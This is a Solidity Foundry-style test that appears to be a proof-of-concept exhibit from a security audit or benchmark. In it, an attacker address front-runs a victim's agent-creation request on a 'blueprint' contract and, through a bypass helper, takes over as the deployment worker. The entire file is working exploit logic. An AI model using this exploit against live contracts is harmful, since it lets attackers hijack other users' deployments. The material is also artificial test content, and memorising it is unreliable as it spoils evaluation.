// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L00_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 requestID = _setup();
        _attack(requestID);
        _assertEffect(requestID);
    }

    function _setup() private returns (bytes32 requestID) {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithToken(
            projectId,
            "test base64 proposal",
            address(0),
            "app.crestal.network",
            address(mockToken)
        );
    }

    function _attack(bytes32 requestID) private {
        bytes memory data = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)",
            projectId,
            requestID
        );
        vm.prank(ATTACKER);
        bool ok = _bypass("attackerAcceptsIssuedDeployment", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }

    function _assertEffect(bytes32 requestID) private {
        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, ATTACKER, "attacker did not become deployment worker");
    }
}
